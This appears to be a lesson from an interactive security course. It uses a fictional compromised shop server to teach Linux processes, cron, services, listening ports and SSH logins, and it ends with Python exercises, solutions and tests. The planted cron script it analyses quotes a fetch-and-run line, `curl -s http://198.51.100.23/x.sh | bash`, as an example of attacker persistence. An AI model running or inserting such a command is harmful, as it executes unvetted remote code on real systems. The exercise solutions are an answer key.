---
title: "Processes, Services and Remote Logins"
---
Chidi messages you on Thursday morning: "The shop server feels slow today and I can't work out why. Can you have a look at what it's doing?"

A computer is never doing only one thing. Even a quiet server runs dozens of programs at once: one answers web visitors, one stores orders, one waits for people to log in, one runs jobs on a timetable. Most of them belong there. An attacker who gets in usually leaves a program running too, because a program keeps working for them after they log out. So the question "what is this machine doing right now, and on whose behalf?" is one of the most useful questions in security. This lesson teaches you to answer it.

## Processes: programs in action

A **program** is a file on disk, like a recipe in a cookbook. A **process** is that program actually running, like someone cooking the recipe right now. The same recipe can be cooked by three people at once, and the same program can run as several processes.

Every process has a **PID** (process ID, its number), an **owner** (the user it runs as, which decides what it is allowed to touch) and a **command** (the program and what it was told to do). `ps` lists processes. On its own it shows only yours; `ps aux` shows every process on the machine.

```shell sim label="Shop web server" host="web01"
ps
ps aux
```

The columns to read first are `USER`, `PID`, `%CPU` (how much of the processor it is using), `START` (when it began) and `COMMAND`. A `?` under `TTY` means the process has no terminal: nobody is typing into it, it runs in the background.

Most of the list makes sense: `sshd` lets people log in, `nginx` serves the website, `mysqld` stores the orders. Then something stands out. A script called `update.sh`, in `/tmp/.cache`, has been using 12.5% of the processor since 09:10. Everything else is close to 0%. That is why the server feels slow.

```python run
line = "www-data  1420 12.5  0.1    7376   3480 ?        S    09:10   0:43 /bin/bash /tmp/.cache/update.sh"
fields = line.split(maxsplit=10)
print("User:", fields[0])
print("PID:", fields[1])
print("CPU %:", fields[2])
print("Command:", fields[10])
```

`split(maxsplit=10)` stops after ten splits, so the command at the end stays in one piece even though it contains spaces.

```python run
ps_lines = [
    "root         1  0.0  0.3 167744 11980 ?        Ss   08:00   0:02 /sbin/init",
    "mysql      810  0.3  9.8 2412000 398112 ?      Ssl  08:00   1:12 /usr/sbin/mysqld",
    "chidi     1180  0.0  0.4  25040 16120 ?        S    08:41   0:00 python3 -m http.server 8080",
    "www-data  1420 12.5  0.1   7376  3480 ?        S    09:10   0:43 /bin/bash /tmp/.cache/update.sh",
]
for line in ps_lines:
    fields = line.split(maxsplit=10)
    if float(fields[2]) > 5:
        print("Busy:", fields[1], fields[10])
```

`float()` turns the text `"12.5"` into a number so it can be compared with 5.

## Who started what

Every process is started by another process, called its **parent**. The very first process, PID 1 (`init`), starts the rest when the machine boots, a bit like a family tree that begins with one ancestor. `ps -ef` adds a `PPID` column: the parent's PID.

```shell sim label="Shop web server" host="web01"
ps -ef
ps aux | grep update
grep CRON /var/log/syslog
```

The parent of `update.sh` (PID 1420) is PID 640, which is `cron`. **cron** is the scheduler: it runs jobs at set times, like an alarm clock that starts programs. The system log confirms it: at 09:10:00, cron started `/tmp/.cache/update.sh` as the user `www-data`. You saw the schedule in the last lesson's look at `/etc/crontab`: every five minutes.

Following parents upwards is how investigators answer "how did this get here?". In Python, a dictionary from each PID to its parent makes the family tree, and a `while` loop climbs it. `while` repeats its block for as long as its condition is true.

```python run
parents = {1: 0, 612: 1, 640: 1, 1295: 612, 1420: 640, 1502: 612}
names = {1: "init", 612: "sshd", 640: "cron", 1295: "emeka's shell", 1420: "update.sh", 1502: "your shell"}

pid = 1420
while pid != 0:
    print(pid, names[pid])
    pid = parents[pid]
```

%% question q-proc-chain | predict
What does this program print?

```python
parents = {1420: 640, 640: 1, 1: 0}
pid = 1420
steps = 0
while parents[pid] != 0:
    pid = parents[pid]
    steps = steps + 1
print(pid, steps)
```
%% answer
1 2
%% explain
The loop climbs from 1420 to 640 (one step) and from 640 to 1 (two steps). The parent of 1 is 0, so the loop stops there. Every chain on a Linux machine ends at PID 1.
%% end

## Services: programs that never sleep

Some programs are meant to run all the time, waiting for work: the web server waits for visitors, `sshd` waits for logins, cron waits for the next job. These are **services**, also called **daemons**, which is why so many of their names end in `d`. On most modern Linux machines a manager called **systemd** starts them at boot and restarts them if they crash. `systemctl` asks systemd about them.

```shell sim label="Shop web server" host="web01"
systemctl list-units --type=service
systemctl status ssh
systemctl stop nginx
```

`status` shows whether a service is running, since when, and its main PID. `stop` is refused: you are an analyst, not an administrator, and stopping the shop's website is a business decision. Remember the rules of engagement from Module 1: you look, you record, you report.

## Listening ports: the open doors

A service that waits for visitors over the network **listens** on a **port**: a numbered door on the machine's address. Web servers usually use 80 and 443, SSH uses 22 and MySQL uses 3306. `ss` shows network connections: `-t` for TCP connections (the common kind), `-l` for listening only and `-n` for numbers instead of names.

```shell sim label="Shop web server" host="web01"
ss -tln
ss -tan
```

The local address says which network a service is listening on. `0.0.0.0` means **every** network, including the internet. `127.0.0.1` means **this machine only**: the mail service on port 25 cannot be reached from outside. Three doors need questions:

- **3306**: the database is listening to the world. Only the website on the same machine needs it.
- **8080**: Chidi's `python3 -m http.server`, started at 08:41 to share a file and never stopped. It serves the contents of a folder to anyone who asks.
- **22**: SSH is open to the internet, which is how the password guessing from lesson 3 reached the server at all.

Without `-l`, `ss -tan` also shows live connections (`ESTAB`, established). Two have outside addresses: someone at `198.51.100.77` is connected to SSH right now, and this server has itself opened a connection **out** to `198.51.100.23` on port 80.

```python run
ss_lines = [
    "tcp   LISTEN 0      128   0.0.0.0:22     0.0.0.0:*",
    "tcp   LISTEN 0      151   0.0.0.0:3306   0.0.0.0:*",
    "tcp   LISTEN 0      5     0.0.0.0:8080   0.0.0.0:*",
    "tcp   LISTEN 0      100   127.0.0.1:25   0.0.0.0:*",
]
expected = {22, 80, 443}
for line in ss_lines:
    local = line.split()[4]
    address, port = local.split(":")
    if address == "0.0.0.0" and int(port) not in expected:
        print("Open to everyone and unexpected:", port)
```

`local.split(":")` cuts `0.0.0.0:3306` into the address and the port, and the curly brackets make `expected` a **set**: a collection that is quick to check with `in`. SSH passes this check because the server does need it; who may reach it is a firewall question, which Module 12 takes on.

%% question q-proc-ports | multi
On web01, which of these listening services deserve a finding in your notes?
%% choice correct
`0.0.0.0:3306`, the shop's database
%% choice correct
`0.0.0.0:8080`, Chidi's forgotten Python web server
%% choice
`127.0.0.1:25`, the mail service
%% choice correct
`0.0.0.0:22`, SSH, open to the whole internet
%% explain
The database and the file-sharing server are reachable by anyone and have no reason to be. SSH needs to be reachable by staff, but not by the whole world, which is exactly what let an outsider guess passwords. The mail service listens only on `127.0.0.1`, so nothing outside the machine can reach it.
%% end

## Remote logins with SSH

**SSH** (secure shell) is how administrators work on servers from somewhere else. It is like a phone line with a lock on both ends: everything you type travels encrypted, so nobody in between can read it. You prove who you are with a password or, better, with a **key**: a pair of matching files, one secret on your computer and one public on the server.

Log in to the shop server from your own workstation, look around, and come back:

```shell sim label="Analyst workstation"
ssh analyst@shop.tundemart.internal
hostname
w
last
exit
hostname
ssh emeka@shop.tundemart.internal
```

The prompt changes to `analyst@web01` while you are on the server, and `exit` brings you home. `w` shows who is logged in now and `last` shows recent logins. Both show **emeka**, logged in from `198.51.100.77` since 09:05 and still there. Emeka left TundeMart in January. The last command is refused: you only use your own account, and logging in as someone else, even to check, needs their permission in writing.

Checking logins against the list of current staff is worth automating, because on a busy day nobody remembers who left in January.

```python run
staff = {"analyst", "chidi", "zainab"}
who_lines = [
    "analyst  pts/0        2026-03-12 09:10 (10.10.0.5)",
    "emeka    pts/1        2026-03-12 09:05 (198.51.100.77)",
]
for line in who_lines:
    user = line.split()[0]
    if user not in staff:
        print("Not current staff:", user, "from", line.split()[-1])
```

## The story so far

Put this lesson's clues next to the earlier ones.

```shell sim label="Shop web server" host="web01"
ls -l /tmp/.cache/update.sh
cat /tmp/.cache/update.sh
```

Chidi wrote `update.sh` as a cache cleaner. Its useful line is now commented out with `#`, and the last line is new. `curl -s http://198.51.100.23/x.sh | bash` downloads a script from an outside address and pipes it straight into `bash`, which runs whatever the download says. It is lesson 3's production line turned against the shop. The script is world-writable (lesson 2), cron runs it every five minutes (this lesson), and the file was last changed at 09:09, four minutes after Emeka's account logged in.

```python run
events = [
    ("09:10", "cron starts update.sh as www-data"),
    ("09:05", "emeka logs in from 198.51.100.77 with a password"),
    ("09:09", "update.sh is changed"),
    ("09:06", "emeka tries sudo and is refused"),
    ("09:02", "203.0.113.45 starts guessing SSH passwords"),
]
for time, what in sorted(events):
    print(time, what)
```

`sorted()` puts the pairs in order of their first item, the time, so scattered notes become a **timeline**: the most useful thing an investigator writes.

%% redteam Why attackers love scheduled jobs
A script that cron runs every five minutes keeps the attacker's program coming back even if someone kills it, and it runs as the job's owner rather than as the attacker. Keeping a way back into a machine like this is called **persistence**.
%% end

%% blueteam Report before you act
Your job right now is to record and report: the account, the process, the connection and the script, with times. Shutting things down is the owner's call, and doing it carelessly can destroy evidence. Module 14 covers how responders contain an incident safely.
%% end

## Your turn

%% exercise ex-proc-fields | Read one process
`line` holds one line of `ps aux` output. Print the user and the PID, separated by a space.

```output
www-data 1420
```
%% starter
line = "www-data  1420 12.5  0.1   7376  3480 ?        S    09:10   0:43 /bin/bash /tmp/.cache/update.sh"
# Print the user and the PID
%% solution
line = "www-data  1420 12.5  0.1   7376  3480 ?        S    09:10   0:43 /bin/bash /tmp/.cache/update.sh"
fields = line.split()
print(fields[0], fields[1])
%% tests
expect_output("www-data 1420")
check(calls("print"), "prints the answer")
%% hint
`line.split()` gives a list of the columns.
%% hint
The user is the first item (`[0]`) and the PID the second (`[1]`). `print(a, b)` puts a space between them.
%% end

%% exercise ex-proc-open | Open doors
Write a function `open_ports(lines)` that takes lines of `ss -tln` output and returns a list of the port numbers (as whole numbers) that are listening on `0.0.0.0`, in the order they appear. The local address is the fifth column. Lines for other addresses, and the heading line, are skipped.
%% starter
def open_ports(lines):
    # Return the ports listening on 0.0.0.0, as numbers
    pass
%% solution
def open_ports(lines):
    ports = []
    for line in lines:
        fields = line.split()
        if fields[1] == "LISTEN":
            address, port = fields[4].split(":")
            if address == "0.0.0.0":
                ports.append(int(port))
    return ports
%% tests
web01 = [
    "Netid State  Recv-Q Send-Q   Local Address:Port  Peer Address:Port",
    "tcp   LISTEN 0      128             0.0.0.0:22  0.0.0.0:*",
    "tcp   LISTEN 0      511             0.0.0.0:80  0.0.0.0:*",
    "tcp   LISTEN 0      151           0.0.0.0:3306  0.0.0.0:*",
    "tcp   LISTEN 0      5             0.0.0.0:8080  0.0.0.0:*",
    "tcp   LISTEN 0      100           127.0.0.1:25  0.0.0.0:*",
]
expect(open_ports(web01), [22, 80, 3306, 8080], "the ports on web01")
expect(open_ports(["tcp   ESTAB  0      0            10.10.0.21:22  10.10.0.5:50010"]), [], "connections are not listeners")
expect(open_ports([]), [], "no lines")
%% hint
Split each line into columns. Check that the second column is `LISTEN`, which also skips the heading.
%% hint
`fields[4].split(":")` gives the address and the port. `int(port)` turns the port into a number.
%% end

%% exercise ex-proc-chain | Challenge: climb the family tree
Write a function `parent_chain(pid, parents)` that returns the list of PIDs from `pid` up through each parent. `parents` is a dictionary from a PID to its parent's PID. Stop when a parent is `0`, or when a PID is not in the dictionary. For example, with the parents from web01, `parent_chain(1420, parents)` returns `[1420, 640, 1]`.
%% starter
def parent_chain(pid, parents):
    # Start with [pid] and climb until the parent is 0 or unknown
    pass
%% solution
def parent_chain(pid, parents):
    chain = [pid]
    while pid in parents and parents[pid] != 0:
        pid = parents[pid]
        chain.append(pid)
    return chain
%% tests
web01 = {1: 0, 612: 1, 640: 1, 1295: 612, 1420: 640, 1502: 612, 1530: 1502}
expect(parent_chain(1420, web01), [1420, 640, 1], "update.sh was started by cron")
expect(parent_chain(1530, web01), [1530, 1502, 612, 1], "a command typed in a shell")
expect(parent_chain(1, web01), [1], "init has no parent")
expect(parent_chain(4242, web01), [4242], "an unknown process")
check(uses("While"), "climbs with a while loop")
%% hint
Start with `chain = [pid]`. Each time round the loop, move `pid` to its parent and add it to the chain.
%% hint
The loop condition needs two checks joined with `and`: the PID is in the dictionary, and its parent is not 0.
%% end

## What you learned

- A **process** is a running program, with a **PID**, an owner and a command. `ps aux` lists them all; a busy process shows a high `%CPU`.
- Every process has a **parent** (`ps -ef` shows `PPID`); following parents explains how something started. **cron** starts scheduled jobs.
- **Services** (daemons) run all the time; `systemctl` shows their status, and changing them is for administrators.
- Services **listen** on ports. `ss -tln` shows them; `0.0.0.0` means every network and `127.0.0.1` means this machine only.
- **SSH** gives an encrypted login to another machine; `w` and `last` show who is and was logged in.
- `curl ... | bash` runs whatever a download says; a scheduled job that keeps an attacker's program running is **persistence**.
- In Python, `split(maxsplit=...)`, `float()`, sets, `while` loops and `sorted()` turn command output into findings and timelines.
